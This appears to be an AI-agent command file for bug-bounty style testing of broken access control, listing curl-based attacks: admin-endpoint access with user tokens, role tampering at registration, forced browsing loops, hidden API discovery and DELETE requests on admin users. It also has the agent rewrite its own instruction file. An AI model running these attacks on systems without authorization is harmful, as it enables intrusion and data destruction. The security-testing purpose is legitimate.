# BAC — Broken Access Control / Privilege Escalation

Target: $ARGUMENTS

Execute a full broken access control and privilege escalation assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "bac"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Map roles and access levels:
- Identify admin/moderator/user/guest roles
- Find admin-only endpoints: /admin, /manage, /internal, /staff
- Find role-differentiated API endpoints
- Find actions that only certain roles should perform

---

## Phase 3 — Attack

### Attack 1 — Horizontal Privilege Escalation
Access another user's resources at the same privilege level (same as IDOR but broader scope):
- Access another user's account settings
- Read another user's private messages
- Export another user's data
- Execute actions on behalf of another user

### Attack 2 — Vertical Privilege Escalation (User → Admin)
Attempt to access admin-only functionality as a regular user:
```bash
curl -s -H "Authorization: Bearer USER_TOKEN" https://target.com/api/admin/users
curl -s -H "Authorization: Bearer USER_TOKEN" https://target.com/api/admin/settings
curl -s -H "Authorization: Bearer USER_TOKEN" https://target.com/admin/dashboard
```

### Attack 3 — Role Parameter Manipulation
Check if role is sent in request body or headers and can be changed:
```bash
# Registration with elevated role:
curl -s -X POST https://target.com/api/register \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"pass","role":"admin"}'

# Profile update with role change:
curl -s -X PUT https://target.com/api/user/profile \
  -H "Authorization: Bearer USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"attacker","role":"admin","is_admin":true}'
```

### Attack 4 — Forced Browsing
Access URLs directly without going through the intended navigation flow:
```bash
for path in /admin /admin/users /admin/settings /admin/logs /admin/delete /manage /staff /internal /superuser /root /console /control-panel /backoffice; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer USER_TOKEN" "https://target.com$path")
  echo "$code $path"
done
```

### Attack 5 — Unpublished API Endpoints
Fetch JS files and search for API routes not exposed in UI:
```bash
curl -s https://target.com/app.js | grep -oE '"/api/[^"]*"' | sort -u
curl -s https://target.com/app.js | grep -oE "'/api/[^']*'" | sort -u
```
Test each discovered endpoint with low-privilege token.

### Attack 6 — HTTP Method on Admin Endpoint
If admin endpoint only blocks GET, try POST/PUT/DELETE:
```bash
curl -s -X POST -H "Authorization: Bearer USER_TOKEN" https://target.com/admin/users/123/delete
curl -s -X DELETE -H "Authorization: Bearer USER_TOKEN" https://target.com/api/admin/users/123
```

### Attack 7 — Cookie/Header Role Value
Check cookies and custom headers for role indicators:
```bash
# Decode cookie, look for role field, re-encode with admin role
# Common patterns: role=user → role=admin, isAdmin=false → isAdmin=true
```

---

## Phase 4 — Confirm

Confirmed if:
- Admin endpoint returns 200 with admin data using regular user token
- Role change persists after re-login
- Forced browsing reaches admin functionality
- Another user's data modified or read

---

## Phase 5 — Report

No confirmed findings: print "No confirmed BAC on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Broken Access Control — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{What access was gained, from what privilege level, to what}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Curl Command (low-priv token accessing high-priv resource)
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request with low-priv token}
```

### Response Evidence
```
{admin/restricted data returned to low-priv user}
```

## Impact
{Concrete — regular user can access/modify admin functions, read all users' data, delete records, etc.}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Enforce authorization server-side on every endpoint. Deny by default. Validate the requesting user's role against required role for each action, not just at the UI layer.
```

---

## Phase 6 — Self-Update

Append new confirmed attack vectors to C:\Users\Harikrishna_Valugond\.claude\commands\bac.md.
